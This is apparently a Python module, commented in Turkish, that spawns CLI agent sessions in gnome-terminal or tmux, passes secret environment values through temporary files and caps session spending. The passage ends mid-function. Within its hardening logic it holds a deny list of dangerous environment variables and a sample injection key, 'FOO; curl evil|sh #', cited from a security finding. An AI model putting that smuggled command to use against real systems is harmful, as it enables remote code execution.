"""Session spawn — gnome-terminal + bir CLI provider (claude, agy, ...).

Bash spawn pattern'inin yerine:
  gnome-terminal -- bash -c "cd CWD && <cli> ... < /dev/null; [ $? -eq 0 ] || exec bash"
  < /dev/null zorunlu (stdin/pty reject olmaz).
  DISPLAY env değişkeni gerekli (headless cron'da otomatik tespit).

Hangi CLI'ın nasıl başlatılacağı (komut satırı, resume-lookup, isimlendirme env'i)
TAMAMEN `providers/` paketinde — burada `cli` string'ine göre dallanma YOK, sadece
`get_provider(cli)` ile arayüz üzerinden çağrı var.
"""
from __future__ import annotations
import errno
import os
import re
import secrets
import shlex
import shutil
import stat
import subprocess
import threading
import time
from pathlib import Path
from time import time as _wall_time     # S4 artık temizliği: `time` modülü testte/koşucuda sahteyle değişir
from typing import Optional

from . import preview
from .diaglog import diag_log
from .discovery import find_sessions
from .paths import CLAUDEOPS_DIR, REPO_DIR, proc_stat_fields
from .providers import get_provider
from .providers.base import McpServerSpec
from .providers.claude_provider import find_latest_jsonl  # geriye-uyum: diğer modüller import ediyor
from .tmux_backend import (
    tmux_attach_shell_fragment, tmux_available, tmux_has_session,
    tmux_new_session_shell_fragment, tmux_spawn_direct,
)

from .envnames import is_safe_env_name   # env_overrides anahtar adı (shell argv'ye gömülür)
# Ad olarak geçerli ama süreç/kabuk davranışını ele geçirebilen değişkenler: env_overrides ile ASLA taşınmaz (review cops 3 Kas).
_DANGEROUS_ENV_NAMES = frozenset({"LD_PRELOAD", "LD_LIBRARY_PATH", "LD_AUDIT", "BASH_ENV", "ENV", "PROMPT_COMMAND", "SHELLOPTS", "BASHOPTS", "PS4", "IFS"})

# gnome-terminal-server sessizce pencere açamadığında ([[spawn-zombie-child-degrades-web-server]],
# kendi D-Bus/uzun-yaşam state bozulması — spawn'a özel değil, bare `gnome-terminal`
# CLI'da bile canlı tekrarlandı 2026-08-27) bir süre bekleyip tmux session hâlâ
# yoksa gnome-terminal'i BİR KAÇ KEZ DAHA dener (2026-08-28 canlı doğrulandı: reboot
# sonrası TAZE bir gnome-terminal-server'la bile TEK SEFERLİK bu şekilde başarısız
# olabiliyor — "ara sıra" flake, kalıcı bozukluk değil; bkz. TODO.md saseppr/agy
# maddesi). Retry'ların hepsi biterse ANCAK O ZAMAN gnome-terminal'siz DOĞRUDAN
# tmux'a düş. Normal (sağlıklı) durumda session ilk denemede görünür — retry/fallback
# gerçekten TETİKLENMESİ nadir olmalı. Toplam bütçe (3×4=12s + fallback) web.py'nin
# `_wait_stable(..., timeout=HANDOVER_PROC_WAIT_SECONDS=25.0)` beklemesinin İÇİNDE
# kalacak şekilde seçildi — üstüne çıkarsa kullanıcı "başlatılamadı" görür, session
# birkaç saniye sonra yine de ayağa kalkar.
FALLBACK_ATTEMPT_WAIT_SECONDS = 4.0
FALLBACK_RETRY_COUNT = 2  # ilk deneme (spawn_session'da zaten atıldı) HARİÇ ek deneme sayısı


def _filter_env_overrides(overrides: dict) -> dict:
    """Komut satırına gömülecek env anahtarları: geçerli ad + tehlikeli-ad listesinde olmayan (sessizce atlanır)."""
    return {k: v for k, v in overrides.items() if is_safe_env_name(k) and k not in _DANGEROUS_ENV_NAMES}


DRY_RUN_PREVIEW_MAX = 600
_SECRET_ENV_RE = re.compile(r"KEY|TOKEN|SECRET|PASSW|CREDENTIAL|AUTH", re.IGNORECASE)


def _dry_run_preview(cwd: str, overrides: dict, cli_invocation: str) -> str:
    """Dry-run satırı: `cd` + ortam + CLI komutu. Öncelik öneki (renice/ionice) gösterilmez; sır adlı env değeri maskelenir
    (çıktı terminale/loga yazılır, çok kullanıcı kancası anahtar döndürebilir). Aşırı uzun komut (uzun prompt) sondan kesilir."""
    env_part = "".join(f"{k}={'***' if _SECRET_ENV_RE.search(k) or is_secret_env_name(k) else shlex.quote(v)} "
                       for k, v in overrides.items())
    out = f"cd {shlex.quote(cwd)} && {env_part}{cli_invocation}"
    return out if len(out) <= DRY_RUN_PREVIEW_MAX else out[:DRY_RUN_PREVIEW_MAX] + "..."


# S4 (sahip, 27 Kas): bu son eklerle biten açılış ortamı komut satırına (tmux/gnome-terminal argv'si, `/proc/*/cmdline`)
# gömülmez; `CLAUDEOPS_DIR/spawn-env/<rastgele>.env` (dizin 0700, dosya 0600) dosyasına yazılır, kabuk onu ALT KABUKTA
# yükleyip hemen siler. Yalnız makinedeki BAŞKA Unix hesaplarına karşı korur: çok kullanıcı kipinde oturumlar aynı Unix
# kullanıcısında koştuğundan panel kullanıcıları arasında koruma DEĞİLDİR (enterprise docs/MULTI-USER.md S1, TBD#177).
_SECRET_ENV_SUFFIXES = ("_KEY", "_TOKEN", "_SECRET", "_PASSWORD", "_PASSWD", "_CREDENTIALS", "_CREDENTIAL",
                        # 28 Kas (TODO rs-prov S4 kalanı): erişim jetonu/parolalı adres/anahtar parolası adları da
                        "_AUTH", "_PAT", "_DSN", "_PASSPHRASE", "_APIKEY")
# Son ekin alt çizgisiz yalın hali de sırdır (`PASSWORD`, `TOKEN`); kayıt TBD#443: karar üç son eki kapsıyordu,
# parola/kimlik bilgisi adları aynı korumaya alındı (yalnız komut satırını etkiler, CLI değeri yine alır).
_SECRET_ENV_BARE = frozenset(s[1:] for s in _SECRET_ENV_SUFFIXES)


def is_secret_env_name(name: str) -> bool:
    """S4: adı sır son ekiyle biten (büyük/küçük harfe duyarlı) ya da yalın sır adı olan ortam değeri."""
    return name.endswith(_SECRET_ENV_SUFFIXES) or name in _SECRET_ENV_BARE
_SPAWN_ENV_DIRNAME = "spawn-env"
_SPAWN_ENV_GRACE_SECONDS = 15.0      # açılış bittikten sonra kabuğun dosyayı kendisinin yükleyip silmesi için tanınan süre
_SPAWN_ENV_STALE_SECONDS = 3600     # yüklenmeden kalan (pencere hiç açılmadı) dosyalar sonraki yazımda silinir


def _spawn_env_token() -> str:
    """Dosya adındaki rastgele parça: eşzamanlı açılışlar birbirinin dosyasını ezmez (yazım ayrıca `O_EXCL`)."""
    return secrets.token_hex(8)


def _prune_spawn_env(dfd: int, now: float) -> None:
    """Eski `.env`/`.tmp` artıklarını siler (bağlantı izlenmez, hata yutulur)."""
    try:
        names = os.listdir(dfd)
    except OSError:
        return
    for ent in names:
        if not ent.endswith((".env", ".tmp")):
            continue
        try:
            st = os.stat(ent, dir_fd=dfd, follow_symlinks=False)
            if now - st.st_mtime > _SPAWN_ENV_STALE_SECONDS:
                os.unlink(ent, dir_fd=dfd)
        except OSError:
            pass


def _write_spawn_env_file(dirpath: str, fname: str, content: str) -> None:
    """Sır ortam dosyası. Dizin: yoksa 0700 kurulur; bağlantı (O_NOFOLLOW), dizin olmayan ya da başkasına ait ise
    `OSError`; grup/diğer izni varsa 0700'e daraltılır. Dosya: geçici adla `O_EXCL|O_NOFOLLOW` 0600 yazılır, sonra
    `link` ile (var olanı EZMEDEN) asıl adına bağlanır. Her hata `OSError` (metinde içerik yok)."""
    os.makedirs(os.path.dirname(dirpath), 0o700, exist_ok=True)
    try:
        os.mkdir(dirpath, 0o700)
    except FileExistsError:
        pass
    dfd = os.open(dirpath, os.O_RDONLY | os.O_DIRECTORY | os.O_NOFOLLOW | os.O_CLOEXEC)
    try:
        st = os.fstat(dfd)
        if st.st_uid != os.geteuid():
            raise PermissionError(errno.EPERM, "başka kullanıcıya ait dizin", dirpath)
        if stat.S_IMODE(st.st_mode) & 0o077:
            os.fchmod(dfd, 0o700)
        _prune_spawn_env(dfd, _wall_time())
        tmp = f".{fname}.tmp"
        fd = os.open(tmp, os.O_WRONLY | os.O_CREAT | os.O_EXCL | os.O_NOFOLLOW | os.O_CLOEXEC, 0o600, dir_fd=dfd)
        try:
            try:
                data = memoryview(content.encode("utf-8", "surrogateescape"))
                while data:
                    data = data[os.write(fd, data):]
            finally:
                os.close(fd)
            os.link(tmp, fname, src_dir_fd=dfd, dst_dir_fd=dfd, follow_symlinks=False)
        finally:
            try:
                os.unlink(tmp, dir_fd=dfd)
            except OSError:
                pass
    finally:
        os.close(dfd)


class _SpawnEnvFile:
    """Bekçinin yeniden açılışta geri yazacağı sır ortam dosyası (TODO 248, S4 kalanı). `repr` içerik göstermez: iş
    parçacığı argümanları ve iz kayıtları sır taşımasın."""
    __slots__ = ("dirpath", "fname", "content")

    def __init__(self, dirpath: str, fname: str, content: str):
        self.dirpath, self.fname, self.content = dirpath, fname, content

    def __repr__(self) -> str:
        return f"_SpawnEnvFile({self.dirpath}/{self.fname}, <redacted>)"


def _restore_spawn_env(env_file: "Optional[_SpawnEnvFile]", name: str, cwd: str, attempt: int) -> bool:
    """Bekçi yeniden açmadan hemen önce: ilk kabuk dosyayı yükleyip sildiyse (oturum sonra düştü) aynı içerikle geri
    yazar; dosya hâlâ duruyorsa dokunmaz (`link` ezmez). Yazılamazsa False: yeniden açılış yapılmaz (kapalı yön)."""
    if env_file is None:
        return True
    try:
        _write_spawn_env_file(env_file.dirpath, env_file.fname, env_file.content)
    except FileExistsError:
        return True
    except OSError as e:
        diag_log("spawn_env_file_refused", name=name, cwd=cwd, attempt=attempt, error=type(e).__name__)
        return False
    return True


def _drop_spawn_env(env_file: "Optional[_SpawnEnvFile]", grace: Optional[float] = None) -> None:
    """Açılış bitti: yüklenmeden kalan sır ortam dosyasını sil (NP-7: `-A` var olan oturuma bağlanınca komut hiç koşmaz,
    dosyayı silecek kabuk yoktur). Oturum görünür olduğunda kabuk dosyayı henüz okumamış olabilir: en çok `grace` sn
    (varsayılan `_SPAWN_ENV_GRACE_SECONDS`) kabuğun kendisinin silmesi beklenir."""
    if env_file is None:
        return
    path = os.path.join(env_file.dirpath, env_file.fname)
    deadline = time.monotonic() + (_SPAWN_ENV_GRACE_SECONDS if grace is None else grace)
    while os.path.lexists(path) and time.monotonic() < deadline:
        time.sleep(0.2)
    try:
        os.unlink(path)
    except OSError:
        pass


# Tek kullanımlık açılış jetonu (24 Ara: yük altında gnome-terminal-server 12 sn pencere açmadı, iki yeniden deneme
# kuyruğa girdi, üçü aynı saniyede açılıp aynı tmux oturumuna üç istemci bağladı). Karar pencerenin İÇİNDE verilir:
# bir mantıksal açılışın bütün pencereleri aynı yolu `mkdir` eder, alamayan 0 ile kapanır. Rust eşi `spawn_exec`te.
_SPAWN_ONCE_DIRNAME = "spawn-once"
_SPAWN_ONCE_STALE_SECONDS = 86400      # alınmış jetonlar sonraki açılışta silinir (alınmayan jeton diskte yer tutmaz)


def _remove_spawn_once(path: str) -> None:
    for op, p in ((os.unlink, os.path.join(path, "pid")), (os.rmdir, path)):
        try:
            op(p)
        except OSError:
            pass


def _new_spawn_once() -> str:
    """Yeni jeton YOLU (kendisi kurulmaz, onu pencere `mkdir` eder); üst dizin 0700 kurulur, eski jetonlar silinir.
    Hata yutulur: dizin yoksa pencere kapısı açık kalır (hiç pencere açmamaktansa eski davranış)."""
    parent = os.path.join(CLAUDEOPS_DIR, _SPAWN_ONCE_DIRNAME)
    try:
        os.makedirs(parent, 0o700, exist_ok=True)
        for ent in os.listdir(parent):
            old = os.path.join(parent, ent)
            if _wall_time() - os.lstat(old).st_mtime > _SPAWN_ONCE_STALE_SECONDS:
                _remove_spawn_once(old)
    except OSError:
        pass
    return os.path.join(parent, _spawn_env_token())


def _spawn_once_command(command: str, token: str) -> str:
    """Pencere kabuğu: jetonu al (başkasındaysa 0 ile çık), `command`i koştur, BAŞARISIZSA jetonu bırak (sonraki deneme
    penceresi devralsın). Başarılı bitişte jeton KALIR: geç açılan kuyruk penceresi oturumu yeniden başlatmaz."""
    t = shlex.quote(token)
    p = shlex.quote(os.path.join(token, "pid"))
    return (f"if mkdir {t} 2>/dev/null; then echo $$ >{p}; elif [ -d {t} ]; then exit 0; fi; "
            f"{command} || {{ rm -f {p}; rmdir {t}; false; }}")


def _release_dead_spawn_once(token: str) -> None:
    """Bekçi, oturum YOKKEN yeniden açmadan önce: jetonu alan pencere kabuğu artık yaşamıyorsa (öldürüldü, ya da
    oturum hemen bitti) bırakır. Kabuk yaşıyorsa ya da bilinmiyorsa dokunmaz."""
    if not token:
        return
    try:
        with open(os.path.join(token, "pid"), "rb") as f:
            pid = int(f.read(32))
    except (OSError, ValueError):
        return
    try:
        if proc_stat_fields(pid)[0] not in ("Z", "X"):
            return
    except (FileNotFoundError, ProcessLookupError):
        pass
    except (OSError, ValueError, IndexError):
        return
    _remove_spawn_once(token)


def detect_display() -> str:
    """DISPLAY'i tespit et: env → :1 → :0 sırasıyla."""
    env = os.environ.get("DISPLAY", "")
    if env:
        return env
    for d in (":1", ":0"):
        # 862: modern Linux'ta X soketi `/tmp/.X11-unix/X<n>`; `-lock` dosyası yoksa da display vardır
        if Path(f"/tmp/.X{d[1:]}-lock").exists() or Path(f"/tmp/.X11-unix/X{d[1:]}").exists():
            return d
    return ":1"


class _HeldUnknown(frozenset):
    """`_ids_held_by_others` keşif patlayınca döner: spawn yolu için boş küme gibi davranır (eski davranış), ama
    "başkası tutuyor mu" sorusunun cevabı BİLİNMEZ; kapalı yöne düşmesi gereken çağıran (takılma kurtarma)
    `isinstance` ile ayırt eder."""


def _ids_held_by_others(name: str) -> frozenset:
    """ŞU AN çalışan BAŞKA session'ların `--resume` ettiği id'ler. Kendi adımız
    bilerek DIŞARIDA: bir handover/respawn sırasında eski process daha ölürken
    (SIGTERM + ~8-10s) yenisi başlarsa, kendi konuşmamızı "başkası tutuyor" sanıp
    fresh açmak konuşmayı koparırdı — asıl önlenmek istenen, FARKLI isimli iki
    session'ın aynı konuşmaya yazması (2026-09-07 canlı node_b vakası).

    İsim eşleşmesi TAM (base değil): `hc` ile `hc20260908` panelin "yeni chat"
    akışıyla açılmış AYRI session'lar, aynı klasörü paylaşırlar ve birbirlerinin
    konuşmasını almamaları gerekir — base'e indirgemek tam da bunu kaçırırdı.

    Discovery herhangi bir sebeple patlarsa boş küme: guard/spawn yolu bir
    iyileştirme yüzünden ASLA çalışmaz hale gelmemeli (eski davranışa düşer). Dönen küme `_HeldUnknown`
    (boş) olur; takılma kurtarması bunu "bilinmiyor" sayıp öldürmez."""
    try:
        live = [s for s in find_sessions(measure_cpu=False) if s.name != name]
    except Exception:
        return _HeldUnknown()
    ids = {s.sid for s in live if s.sid}
    # Adlar da kümenin İÇİNDE: `--new` ile açılmış bir session'ın sid'i komut
    # satırında hiç yok, ama provider transcript'i (claude jsonl'ının
    # `customTitle`'ı) sahibini ADIYLA yazıyor — o yüzden "kim tutuyor" sorusunun
    # cevabı bazen id, bazen isim.
    ids |= {s.name for s in live if s.name}
    return frozenset(ids)



SESSION_USD_CAP_KEY = "CLAUDEOPS_SESSION_USD_CAP"


def _apply_hook_session_cap(hook_env: dict, cli_opts, provider):
    """Kanca env'inde `CLAUDEOPS_SESSION_USD_CAP` (kullanıcının kalan günlük USD'si) varsa env'den ÇIKARIR (oturuma sızmaz) ve cap'i kabul eden
    provider'da (ucli) `cli_opts["max_session_usd"]` = min(kayıttaki/ayardaki tavan, kanca tavanı) yapar. 0/boş/bozuk tavan yok sayılır."""
    raw = hook_env.pop(SESSION_USD_CAP_KEY, None)
    if raw is None or not getattr(provider, "accepts_cli_opts", False):
        return cli_opts
    try:
        cap = float(str(raw).strip())
    except ValueError:
        return cli_opts
    if not (cap > 0) or cap == float("inf"):
        return cli_opts
    cap = max(cap, 0.01)
    opts = dict(cli_opts or {})
    try:
        cur = float(opts.get("max_session_usd") or 0)
    except (TypeError, ValueError):
        cur = 0.0
    if not cur:
        from .ucli_session_opts import default_max_session_usd
        cur = default_max_session_usd()
    opts["max_session_usd"] = min(cur, cap) if cur > 0 else cap
    return opts


BRAIN_NAME_PREFIXES = ("degnekci",)      # değnekçi beyin oturumları düşük öncelikli AÇILMAZ (panelle aynı öncelik)


def spawn_priority_prefix(name: str) -> str:
    """Kabuğa gömülecek `renice/ionice` öneki ("" = yok). Ayar `spawn_nice` (varsayılan 10; off/0/geçersiz = yok); değnekçi beyni muaf.
    Kabuk süreci kendini (`$$`) düşürür, `exec` edilen/çocuk CLI ve onun başlattığı her şey (benchmark dahil) bunu miras alır.
    Komutlar hata verirse (renice/ionice yok, izin) sessizce geçer: oturum yine açılır."""
    if str(name or "").startswith(BRAIN_NAME_PREFIXES):
        return ""
    try:
        from .settings import load_settings
        raw = str(load_settings().get("spawn_nice", "10")).strip().lower()
    except Exception:
        raw = "10"
    if raw in ("", "off", "0", "no", "false"):
        return ""
    try:
        n = int(raw)
    except ValueError:
        return ""
    if not 1 <= n <= 19:
        return ""
    return f"{{ renice -n {n} -p $$ >/dev/null 2>&1; ionice -c2 -n7 -p $$ >/dev/null 2>&1; true; }} && "


def spawn_session(
    name: str,
    cwd: str,
    model: str,
    display: Optional[str] = None,
    permission_mode: str = "auto",
    effort: str = "max",
    force_new: bool = False,
    prompt: Optional[str] = None,
    dry_run: bool = False,
    cli: str = "claude",
    mcp_server: Optional[McpServerSpec] = None,
    hidden: bool = False,
    cli_opts: Optional[dict] = None,
    resume_id: Optional[str] = None,
) -> str:
    """Session'ı gnome-terminal ile aç (hangi CLI: `cli` — provider registry'den çözülür).

    force_new=True → fresh/new (konuşma sıfırdan).
    force_new=False → provider'ın kendi resume-lookup'ı (claude: jsonl, agy:
    conversations-cache), yoksa fresh.
    resume_id → verilirse arama YAPILMAZ, o konuşma sürdürülür (çağıran hangi konuşma olduğunu ve başkasının
    tutmadığını kendisi doğrular; ör. takılan oturumu kurtarma). `force_new` bunu da ezer.
    prompt → fresh açılışta opsiyonel ilk mesaj (verilmezse boş/idle başlar). METİN ARGV'YE GİRER (başka hesaplar okur):
    `handover._defers_first_prompt(cli)` doğruysa çağıran burada None verip `_send_first_prompt` ile gönderir (C5).
    mcp_server (Phase 3, TOBEDECIDED#15) → verilirse `provider.mcp_launch_args()`
    üzerinden bu CLI'ya bağlanır (claude/codex: çağrı-başına; agy: hiçbir etkisi
    yok, `mcp_launch_args()` boş döner — bkz. `mcp_setup_command()`). VARSAYILAN
    None = bugünkü davranış birebir (extra_args boş liste, hiçbir mevcut çağıran
    dokunmadı).
    hidden=True → gnome-terminal HİÇ denenmez, `gnome-terminal binary yok`
    dalıyla AYNI zaten-canlı-doğrulanmış headless yola (`tmux_spawn_direct`)
    düşer (2026-09-17, "resume snapshot" için — pencere açmadan tmux-arkaplanda
    başlat). Sonradan `open_window()` ile normal şekilde pencere bağlanabilir.
    VARSAYILAN False = bugünkü davranış birebir, hiçbir mevcut çağıran etkilenmez.

    dry_run=True → yan etkisiz (`preview.preview_only`): hiçbir dosya yazılmaz/silinmez, komut koşturulmaz.

    Returns: "resume:<id[:8]>", "new", veya "[dry-run] ..." dry_run modunda.
    """
    if dry_run and not preview.active():
        # Bütün argümanlar ADIYLA iletilir (`locals()` burada yalnız parametreleri tutar): yeni parametre eklenip bu satır
        # unutulursa kuru koşuda sessizce varsayılana düşmesin (imza testi `test_spawn_dry_run_forwards_every_argument`).
        args = dict(locals())
        with preview.preview_only():
            return spawn_session(**args)
    provider = get_provider(cli)

    if display is None:
        display = detect_display()

    if force_new:
        resume_id = None
    elif not resume_id:
        resume_id = provider.resolve_resume_id(cwd, in_use=_ids_held_by_others(name), session_name=name)
    kind = "new" if resume_id is None else f"resume:{resume_id[:8]}"

    # Tek geçit: TÜM spawn yolları (panel, rc, handover, snapshot, guard) buradan geçer.
    # Model bazlı bilgisi olan provider'da (agy kimlik kademesi, codex önbelleği) desteklenmeyen
    # effort modele uygun olana çekilir; bilgi yoksa aynen geçer (bkz. CliProvider.resolve_effort).
    requested_effort = effort
    try:
        effort = provider.resolve_effort(model, effort)
    except Exception:  # bir çözümleyici hatası ASLA spawn'ı engellemesin: istenen aynen geçer
        effort = requested_effort
    if effort != requested_effort:
        diag_log("spawn_effort_adjusted", name=name, cli=cli, model=model,
                 requested=requested_effort, used=effort)

    if mcp_server is None and cli == "claude":     # K14: eklenti MCP'si (ör. notes) koşulu tutan cwd'de, YALNIZ açıkça mcp_server verilmediyse
        try:
            from . import extensions
            mcp_server = extensions.session_mcp_spec(cwd)
        except Exception:      # noqa: BLE001  spawn ASLA buna takılmaz
            mcp_server = None
    if mcp_server is None:
        extra_args = []
    elif getattr(provider, "mcp_needs_cwd", False):     # ucli: kayıt oturum köküne (`ROOT/.ucli/mcp.json`) yazılır
        extra_args = provider.mcp_launch_args(mcp_server, cwd=cwd)
    else:
        extra_args = provider.mcp_launch_args(mcp_server)
    # Kanca (çok kullanıcı) build'DEN ÖNCE çağrılır: SpawnRefused erken yükselir ve kancanın oturum-USD-tavanı ucli argv'sine girebilir.
    from . import authz as _authz
    hook_env = _authz.spawn_env(cli, name, cwd)     # çok kullanıcı: kullanıcı başına sağlayıcı dizini / SpawnRefused (kanca yoksa {})
    cli_opts = _apply_hook_session_cap(hook_env, cli_opts, provider)
    # `cli_opts` YALNIZ kabul eden provider'a (ucli) geçer: diğerlerinin çağrısı ve argv'si birebir aynı kalır.
    opt_kwargs = {"cli_opts": cli_opts} if (cli_opts and getattr(provider, "accepts_cli_opts", False)) else {}
    cli_invocation = provider.build_inner_command(cwd, model, permission_mode, effort,
                                                   resume_id, prompt, name, extra_args=extra_args, **opt_kwargs)

    # env_overrides (ör. agy'nin COPS_NAME'i) Popen'ın env dict'ine DEĞİL, komut
    # satırının kendisine `env KEY=VAL ... <binary>` olarak gömülüyor — tmux zaten
    # çalışan bir server'da yeni session açarken kendi `update-environment`
    # varsayılan listesi (DISPLAY, SSH_AUTH_SOCK, ...) DIŞINDAKİ her şeyi
    # SESSİZCE YOK SAYIYOR (canlı doğrulandı: Popen env'ine COPS_NAME koymak
    # tmux-backed agy session'ında proc'a hiç ulaşmadı). Komut satırına `env` ile
    # gömmek bu env-inheritance tuhaflığını tamamen atlar.
    overrides = dict(provider.env_overrides(name))
    overrides.update(hook_env)
    # Savunma-derinliği: env-var İSMİ (`k`) burada da doğrulanıyor — asıl kapı
    # settings.py::save_settings (BYOK_ENV_NAME_RE) ama `env_overrides()`
    # teorik olarak BAŞKA bir yoldan da (settings.json dışı) gelebilir; sadece
    # DEĞERİ (`v`) quote'layıp İSMİ çıplak bırakmak `{"FOO; curl evil|sh #":"1"}`
    # gibi bir anahtarla komut enjeksiyonuna açıktı (Antigravity SEC-02, en
    # kritik bulgu). Geçersiz bir isim sessizce ATLANIR (fırlatmaz) — COPS_NAME
    # gibi zaten-güvenli, kod-içi sabit isimler asla bu filtreye takılmaz.
    overrides = _filter_env_overrides(overrides)
    # S4: sır adlı değerler komut satırına girmez (bkz. `_SECRET_ENV_SUFFIXES`); dosya alt kabukta yüklenip silinir,
    # kalan `exec bash` kabuğuna sızmaz. Sır yoksa komut eskisiyle birebir aynı.
    secret_env = {k: v for k, v in overrides.items() if is_secret_env_name(k)}
    env_prefix = "".join(f"{k}={shlex.quote(v)} " for k, v in overrides.items() if k not in secret_env)
    launch = f"{env_prefix}{cli_invocation}"
    env_dir = env_file = ""
    env_record = None
    if secret_env:
        env_dir = os.path.join(CLAUDEOPS_DIR, _SPAWN_ENV_DIRNAME)
        env_file = os.path.join(env_dir, f"{_spawn_env_token()}.env")
        q = shlex.quote(env_file)
        launch = f"( . {q} && rm -f {q} && {launch} )"
    inner = f"cd {shlex.quote(cwd)} && {spawn_priority_prefix(name)}{launch}"

    if dry_run:
        return f"[dry-run] {kind}  cmd: {_dry_run_preview(cwd, overrides, cli_invocation)}"

    if secret_env:     # kapalı yön: dosya güvenle yazılamazsa sır komut satırına düşmez, oturum açılmaz
        env_record = _SpawnEnvFile(env_dir, os.path.basename(env_file),
                                   "".join(f"export {k}={shlex.quote(v)}\n" for k, v in secret_env.items()))
        try:
            _write_spawn_env_file(env_record.dirpath, env_record.fname, env_record.content)
        except OSError as e:
            diag_log("spawn_env_file_refused", name=name, cli=cli, error=type(e).__name__)
            raise _authz.SpawnRefused("secret_env_file", type(e).__name__) from None

    if not any("\0" in s for s in (name, cwd, inner, display)):     # NUL'lu açılış başlayamaz: eski oturuma dokunulmaz
        _reclaim_ghost_session(name, cli)
        if tmux_available() and tmux_has_session(name):     # `new-session -A` ona sessizce bağlanırdı, CLI hiç başlamazdı
            diag_log("spawn_name_taken", name=name, cli=cli)
            _drop_spawn_env(env_record, 0)
            raise _authz.SpawnRefused("tmux_session_exists", _NAME_TAKEN.format(name=name))

    # CLAUDE*/GEMINI*/ANTIGRAVITY*-prefixed env (CLAUDECODE, CLAUDE_CODE_SESSION_ID,
    # CLAUDE_CODE_CHILD_SESSION, messaging socket/token, pinned EXECPATH,
    # CLAUDE_EFFORT/PID...) is THIS process's own session identity. Spawned fleet
    # sessions are independent top-level sessions, not children — inheriting it
    # makes claude/agy think it's a child session and DISABLE TRANSCRIPT SAVING
    # ("Transcript saving is off — inherited CLAUDE_CODE_CHILD_SESSION marker",
    # found 2026-08-24 spawning from within a claude-run Bash tool/py-cops-web).
    # Stripped unconditionally (not just for the CLI being launched) since the
    # contamination source is the CALLING process's env, not the target CLI.
    env = {k: v for k, v in os.environ.items() if not k.startswith(("CLAUDE", "GEMINI", "ANTIGRAVITY"))}
    env["DISPLAY"] = display

    # gnome-terminal binary'si HİÇ YOKSA (masaüstü paketleri kurulu olmayan headless
    # bir sunucu — ör. uzak Ubuntu host) _launch_gnome_terminal'i (ve onun ardından
    # FALLBACK_RETRY_COUNT kez tekrar denenecek _fallback_watchdog'u) hiç tetikleme:
    # binary yoksa hiçbir zaman var olmayacak, 3x deneme sadece ~12s'i boşa harcar.
    # tmux varsa doğrudan headless spawn'a düş; tmux da yoksa hiçbir şey açılmaz ama
    # bu fonksiyon yine de normal döner — gerçek başarı/başarısızlık her zaman
    # olduğu gibi web.py._start()'ın _wait_stable() ile yaptığı proc-varlığı
    # kontrolünden belirlenir, bu fonksiyonun dönüş değeri hiçbir zaman "kesin
    # başarılı" garantisi vermedi.
    no_gt = shutil.which("gnome-terminal") is None
    if hidden or no_gt:
        if no_gt:
            diag_log("spawn_no_gnome_terminal", name=name, cwd=cwd, tmux=tmux_available())
        if tmux_available():
            ok = tmux_spawn_direct(name, cwd, inner, env)
            diag_log("spawn_hidden" if hidden and not no_gt else "spawn_direct_headless",
                      name=name, cwd=cwd, ok=ok)
            if not ok and env_record is not None:     # zaman aşımında oturum yine de kurulmuş olabilir: hemen silinmez
                threading.Thread(target=_drop_spawn_env, args=(env_record,), daemon=False).start()
        else:
            if not no_gt:     # gizli başlatma + tmux yok: hiçbir şey açılmadı (gtsiz dalda iz zaten yukarıda)
                diag_log("spawn_hidden_no_tmux", name=name, cwd=cwd)
            _drop_spawn_env(env_record, 0)
        return kind

    # tmux-backed going forward (spawn is the ONLY launch path, so the tmux server —
    # whenever/wherever first bootstrapped — always inherits this already-scrubbed
    # env for its whole lifetime; no separate scrubbing needed). If tmux isn't
    # installed, degrade silently to today's exact plain-bash spawn — a missing
    # optional binary must never fail the spawn itself.
    once = ""
    if tmux_available():
        try:
            fragment = tmux_new_session_shell_fragment(name, cwd, inner)
        except ValueError:
            # tmux'ta hedeflenemeyen ad: hiçbir şey açılmaz; çağıran süreç yokluğundan "olmadı" görür.
            diag_log("spawn_bad_name", name=name, cwd=cwd)
            _drop_spawn_env(env_record, 0)
            return kind
        once = _new_spawn_once()
        window_cmd = f"{_spawn_once_command(fragment, once)}{WINDOW_TAIL}"
    else:     # bekçi yok, tek pencere: jeton gerekmez (`kill.is_window_wrapper` betiğin `cd ` ile başlamasını ister)
        window_cmd = f"{inner}{WINDOW_TAIL}"

    if not _launch_gnome_terminal(name, cwd, window_cmd, env):
        diag_log("spawn_launch_failed", name=name, cwd=cwd)
        if not tmux_available():     # bekçi yok: dosyayı yükleyecek kimse kalmadı
            _drop_spawn_env(env_record, 0)

    if tmux_available():
        # spawn_session() kendisi hâlâ ANINDA döner (guard_lock hold süresini UZATMAZ,
        # web.py'de zaten spawn_session sonrası AYRI bir _wait_stable bekleme adımı var).
        # AMA bu thread daemon=FALSE OLMALI: rc.py/handover.py/stuck.py gibi kısa-ömürlü
        # CLI çağıranlar spawn_session() döner dönmez döngüdeki sıradaki isme geçip
        # saniyeler içinde process'i TAMAMEN kapatıyor — daemon=True olsaydı interpreter
        # çıkışında thread ANINDA öldürülür, fallback HİÇ TETİKLENMEZ (canlı test 2026-08-27:
        # kısa ömürlü bir python3 -c script'inde tam bunu doğruladım). daemon=False →
        # Python, ana thread bitse bile TÜM non-daemon thread'ler tamamlanana kadar
        # process'i canlı tutar — worst-case ek gecikim ~(FALLBACK_RETRY_COUNT+1)×
        # FALLBACK_ATTEMPT_WAIT_SECONDS + tmux timeout'u (sınırlı, asla hang etmez),
        # py/cops web gibi zaten uzun-yaşayan çağıranlarda hiç fark edilmez.
        threading.Thread(target=_fallback_watchdog, args=(name, cwd, inner, env, window_cmd, env_record, once),
                          daemon=False).start()
    return kind


def _reopen_refusal(spawn, **kwargs) -> str:
    """Çalışan oturum ÖLDÜRÜLMEDEN önceki yan etkisiz ön denetim: aynı argümanlarla yeniden açılabilir mi. "" = açılabilir,
    dolu = neden (çağıran öldürmez). Panelin `_adopt` ön denetiminin CLI karşılığı: `spawn` (çağıranın `spawn_session`ı)
    kuru koşar; kuru koşunun görmediği iki engel (olmayan klasör, tmux'ta hedeflenemeyen ad) ayrıca bakılır.
    Beklenmeyen hata da reddir: gerçek açılış büyük olasılıkla aynı yerde düşerdi."""
    name, cwd = kwargs["name"], kwargs["cwd"]
    if not os.path.isdir(cwd):
        return f"klasör yok: {cwd}"
    try:
        with preview.preview_only():
            if tmux_available():
                tmux_new_session_shell_fragment(name, cwd, "true")
            spawn(**{**kwargs, "dry_run": True})
    except ValueError as e:         # ör. hizmet anahtarı yok, günlük tavan, SpawnRefused
        return str(e)[:200] or type(e).__name__
    except Exception as e:          # noqa: BLE001  metin sır taşıyabilir: yalnız sınıf adı
        return type(e).__name__
    finally:
